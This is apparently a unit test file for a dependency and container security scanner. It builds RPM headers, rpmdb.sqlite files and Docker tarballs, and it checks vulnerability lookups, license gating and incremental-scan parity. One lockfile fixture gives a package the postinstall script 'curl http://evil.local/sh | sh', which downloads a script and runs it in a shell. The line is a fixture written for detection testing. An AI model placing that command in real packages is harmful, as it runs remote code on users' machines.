// test/unit/step33-v610-rpm-validation.test.js
// Gate 4 validation & parity suite (`v6.1.0`):
// - P1-04: Native RPM SQLite (`rpmdb.sqlite`) + RPM manifest inventory parsing across RHEL/Rocky/Alma/Fedora
// - P3-07: Docs metric sync & exit-code verification script
// - VAL-01 / VAL-02 / VAL-04: Accuracy corpus & deterministic incremental warm/cold parity

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const os = require('os');
const path = require('path');
const Database = require('better-sqlite3');

const ROOT = path.resolve(__dirname, '../..');

function makeTempDir(prefix) {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

function buildBinaryRpmHeader({ name, version, release, epoch = null, license = 'MIT', arch = 'x86_64', sourceRpm = null, includeLeadMagic = false }) {
  const entries = [];
  const dataChunks = [];
  let offset = 0;

  const pushStr = (tag, str) => {
    const buf = Buffer.from(`${str}\0`, 'utf8');
    entries.push({ tag, type: 6, offset, count: 1 });
    dataChunks.push(buf);
    offset += buf.length;
  };
  const pushInt32 = (tag, val) => {
    const pad = (4 - (offset % 4)) % 4;
    if (pad > 0) {
      dataChunks.push(Buffer.alloc(pad, 0));
      offset += pad;
    }
    const buf = Buffer.alloc(4);
    buf.writeInt32BE(val, 0);
    entries.push({ tag, type: 4, offset, count: 1 });
    dataChunks.push(buf);
    offset += 4;
  };

  pushStr(1000, name);
  pushStr(1001, version);
  pushStr(1002, release);
  if (epoch !== null) pushInt32(1003, epoch);
  if (license) pushStr(1014, license);
  if (arch) pushStr(1022, arch);
  if (sourceRpm) pushStr(1044, sourceRpm);

  const store = Buffer.concat(dataChunks);
  const lead = includeLeadMagic ? Buffer.from([0x8e, 0xad, 0xe8, 0x01, 0x00, 0x00, 0x00, 0x00]) : Buffer.alloc(0);
  const hdrMeta = Buffer.alloc(8);
  hdrMeta.writeUInt32BE(entries.length, 0);
  hdrMeta.writeUInt32BE(store.length, 4);

  const indexBuf = Buffer.alloc(entries.length * 16);
  entries.forEach((e, idx) => {
    indexBuf.writeUInt32BE(e.tag, idx * 16);
    indexBuf.writeUInt32BE(e.type, idx * 16 + 4);
    indexBuf.writeUInt32BE(e.offset, idx * 16 + 8);
    indexBuf.writeUInt32BE(e.count, idx * 16 + 12);
  });

  return Buffer.concat([lead, hdrMeta, indexBuf, store]);
}

function makeUstarBlock(name, contentBuf) {
  const hdr = Buffer.alloc(512, 0);
  hdr.write(name, 0, Math.min(99, name.length), 'utf8');
  hdr.write('0000644\0', 100, 8, 'ascii');
  hdr.write('0000000\0', 108, 8, 'ascii');
  hdr.write('0000000\0', 116, 8, 'ascii');
  hdr.write(contentBuf.length.toString(8).padStart(11, '0') + '\0', 124, 12, 'ascii');
  hdr.write('00000000000\0', 136, 12, 'ascii');
  hdr.fill(0x20, 148, 156);
  hdr.write('0', 156, 1, 'ascii');
  hdr.write('ustar\0', 257, 6, 'ascii');
  hdr.write('00', 263, 2, 'ascii');
  let sum = 0;
  for (let i = 0; i < 512; i++) sum += hdr[i];
  hdr.write(sum.toString(8).padStart(6, '0') + '\0 ', 148, 8, 'ascii');
  const pad = contentBuf.length % 512 === 0 ? Buffer.alloc(0) : Buffer.alloc(512 - (contentBuf.length % 512), 0);
  return Buffer.concat([hdr, contentBuf, pad]);
}

describe('Step 33 (v6.1.0): RPM Container Inventory, Docs Sync & Validation Parity', () => {
  it('P1-04: parses native RPM SQLite (`rpmdb.sqlite`), binary RPM headers, and OCI whiteouts into PURLs and OSV lookups', async () => {
    const { parseRpmHeaderBlob, parseRpmSqliteBuffer } = require(path.join(ROOT, 'src/features/container/os-packages.parser'));
    const { analyzeContainer } = require(path.join(ROOT, 'src/features/container'));

    const headerWithMagic = buildBinaryRpmHeader({
      name: 'openssl-libs',
      version: '3.0.7',
      release: '27.el9',
      epoch: 1,
      license: 'Apache-2.0',
      arch: 'x86_64',
      sourceRpm: 'openssl-3.0.7-27.el9.src.rpm',
      includeLeadMagic: true
    });
    const parsedMagic = parseRpmHeaderBlob(headerWithMagic);
    assert.deepEqual(parsedMagic, {
      name: 'openssl-libs',
      version: '1:3.0.7-27.el9',
      sourceName: 'openssl',
      license: 'Apache-2.0',
      arch: 'x86_64'
    });

    const dir = makeTempDir('devcompass-rpm-tar-');
    try {
      const dbPath = path.join(dir, 'rpmdb.sqlite');
      const db = new Database(dbPath);
      db.exec('CREATE TABLE Packages (hnum INTEGER PRIMARY KEY, blob BLOB NOT NULL)');
      const stmt = db.prepare('INSERT INTO Packages (hnum, blob) VALUES (?, ?)');
      stmt.run(1, buildBinaryRpmHeader({
        name: 'openssl-libs',
        version: '3.0.7',
        release: '27.el9',
        epoch: 1,
        license: 'Apache-2.0',
        arch: 'x86_64',
        sourceRpm: 'openssl-3.0.7-27.el9.src.rpm'
      }));
      stmt.run(2, buildBinaryRpmHeader({
        name: 'curl',
        version: '7.76.1',
        release: '29.el9',
        license: 'MIT',
        arch: 'x86_64',
        sourceRpm: 'curl-7.76.1-29.el9.src.rpm'
      }));
      db.close();

      const sqliteBuf = fs.readFileSync(dbPath);
      const parsedPkgs = parseRpmSqliteBuffer(sqliteBuf, { id: 'rocky', osvEcosystem: 'Rocky Linux:9' });
      assert.equal(parsedPkgs.length, 2);
      assert.equal(parsedPkgs[0].purl, 'pkg:rpm/rocky/openssl-libs@1%3A3.0.7-27.el9?arch=x86_64');
      assert.equal(parsedPkgs[1].ecosystem, 'Rocky Linux:9');

      // Build Docker save tar with Rocky 9 /usr/lib/sysimage/rpm/rpmdb.sqlite
      const layerBuf = Buffer.concat([
        makeUstarBlock('etc/os-release', Buffer.from('ID="rocky"\nVERSION_ID="9.4"\nPRETTY_NAME="Rocky Linux 9.4"\n')),
        makeUstarBlock('usr/lib/sysimage/rpm/rpmdb.sqlite', sqliteBuf),
        Buffer.alloc(1024, 0)
      ]);
      const tarPath = path.join(dir, 'rocky9.tar');
      fs.writeFileSync(tarPath, Buffer.concat([
        makeUstarBlock('manifest.json', Buffer.from(JSON.stringify([{ Config: 'cfg.json', RepoTags: ['rocky:9.4'], Layers: ['layer.tar'] }]))),
        makeUstarBlock('cfg.json', Buffer.from(JSON.stringify({ config: { User: '1000', Healthcheck: { Test: ['CMD', 'true'] } } }))),
        makeUstarBlock('layer.tar', layerBuf),
        Buffer.alloc(1024, 0)
      ]));

      const queriedEcosystems = [];
      const res = await analyzeContainer(dir, {
        tarball: tarPath,
        failOn: 'high',
        useCache: false,
        osvClient: {
          async batchQuery(pkgs, ecosystem) {
            queriedEcosystems.push({ ecosystem, pkgs });
            return pkgs.map(p => ({
              package: p.name,
              version: p.version,
              vulnerabilities: (p.name === 'openssl' || p.name === 'openssl-libs')
                ? [{
                  id: 'RHSA-2026:1234',
                  severity: 'HIGH',
                  cvssScore: 7.5,
                  summary: 'OpenSSL vulnerability in EL9',
                  fixedVersions: ['1:3.0.7-28.el9']
                }]
                : []
            }));
          }
        }
      });

      assert.equal(res.incomplete, false, `unexpected incomplete: ${res.incompleteReasons.join('; ')}`);
      assert.equal(res.inventories[0].hasRpmDb, true);
      assert.equal(res.inventories[0].osPackageCount, 2);
      assert.equal(queriedEcosystems[0].ecosystem, 'Rocky Linux:9');
      assert.ok(res.findings.some(f => f.ruleId === 'container-os-vuln' && f.advisoryIds?.includes('RHSA-2026:1234')));
      assert.equal(res.exitCode, 1);

      // Legacy BerkeleyDB `Packages` without `rpmdb.sqlite` still flags incomplete honestly
      const bdbDir = makeTempDir('devcompass-rpm-bdb-');
      try {
        fs.mkdirSync(path.join(bdbDir, 'etc'), { recursive: true });
        fs.mkdirSync(path.join(bdbDir, 'var/lib/rpm'), { recursive: true });
        fs.writeFileSync(path.join(bdbDir, 'etc/os-release'), 'ID=centos\nVERSION_ID="7"\n');
        fs.writeFileSync(path.join(bdbDir, 'var/lib/rpm/Packages'), Buffer.from('legacy-bdb-placeholder'));
        const bdbRes = await analyzeContainer(bdbDir, { offline: true, failOnIncomplete: true });
        assert.equal(bdbRes.incomplete, true);
        assert.equal(bdbRes.exitCode, 2);
        assert.ok(bdbRes.incompleteReasons.some(r => /BerkeleyDB|RPM/i.test(r)));
      } finally {
        fs.rmSync(bdbDir, { recursive: true, force: true });
      }
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  it('VAL-01 / VAL-02 / VAL-04: accuracy corpus detects nested CVEs, nested SPDX clauses, and preserves cold/warm parity', async () => {
    const { isLicenseBlocked } = require(path.join(ROOT, 'src/core/services/policy-gate'));
    const { runAnalyze } = require(path.join(ROOT, 'src/features/analyze'));

    // License compliance ground-truth matrix
    assert.equal(isLicenseBlocked('MIT AND (Apache-2.0 OR GPL-3.0-only)', ['GPL-3.0-only']), false);
    assert.equal(isLicenseBlocked('MIT AND (Apache-2.0 AND GPL-3.0-only)', ['GPL-3.0-only']), true);
    assert.equal(isLicenseBlocked('(GPL-2.0-or-later WITH Classpath-exception-2.0) OR MIT', ['GPL-2.0']), false);

    // Deterministic cold vs warm incremental parity on an offline mixed project
    const proj = makeTempDir('devcompass-val04-');
    const home = makeTempDir('devcompass-val04-home-');
    const prevHome = process.env.DEVCOMPASS_HOME;
    process.env.DEVCOMPASS_HOME = home;
    try {
      fs.writeFileSync(path.join(proj, 'package.json'), JSON.stringify({
        name: 'val-parity',
        version: '1.0.0',
        license: 'MIT',
        dependencies: { directpkg: '1.0.0' }
      }));
      fs.writeFileSync(path.join(proj, 'package-lock.json'), JSON.stringify({
        name: 'val-parity',
        version: '1.0.0',
        lockfileVersion: 3,
        packages: {
          '': { name: 'val-parity', version: '1.0.0', license: 'MIT', dependencies: { directpkg: '1.0.0' } },
          'node_modules/directpkg': { version: '1.0.0', license: 'MIT', dependencies: { nestedpkg: '0.1.0' } },
          'node_modules/nestedpkg': { version: '0.1.0', license: 'GPL-3.0-only', hasInstallScript: true, scripts: { postinstall: 'curl http://evil.local/sh | sh' } }
        }
      }));
      fs.mkdirSync(path.join(proj, 'src'), { recursive: true });
      fs.writeFileSync(path.join(proj, 'src/index.js'), "const d = require('directpkg');\nmodule.exports = { d };\n");

      const cold = await runAnalyze({
        projectPath: proj,
        offline: true,
        incremental: true,
        silent: true,
        saveHistory: false,
        failOnLicenses: ['GPL-3.0-only']
      });
      const warm = await runAnalyze({
        projectPath: proj,
        offline: true,
        incremental: true,
        silent: true,
        saveHistory: false,
        failOnLicenses: ['GPL-3.0-only']
      });

      assert.equal(cold.exitCode, 1);
      assert.equal(warm.exitCode, cold.exitCode);
      assert.equal(warm.healthScore, cold.healthScore);
      assert.deepEqual(warm.issues.map(i => i.id).sort(), cold.issues.map(i => i.id).sort());
      assert.equal(warm.metadata.incremental.enabled, true);
    } finally {
      if (prevHome === undefined) delete process.env.DEVCOMPASS_HOME;
      else process.env.DEVCOMPASS_HOME = prevHome;
      fs.rmSync(proj, { recursive: true, force: true });
      fs.rmSync(home, { recursive: true, force: true });
    }
  });

  it('P3-07: sync-docs-metrics collects live counts and verifies README metrics and exit codes', () => {
    const { collectMetrics, updateReadmeContent, verifyReadmeMetrics } = require(path.join(ROOT, 'scripts/sync-docs-metrics'));
    const metrics = collectMetrics();
    assert.ok(metrics.jsCount > 200);
    assert.ok(metrics.jsonCount >= 10);
    assert.ok(metrics.aggressiveChecks >= 25);

    const readme = fs.readFileSync(path.join(ROOT, 'README.md'), 'utf8');
    const synced = updateReadmeContent(readme, metrics);
    const errors = verifyReadmeMetrics(synced, metrics);
    assert.deepEqual(errors, []);
  });
});
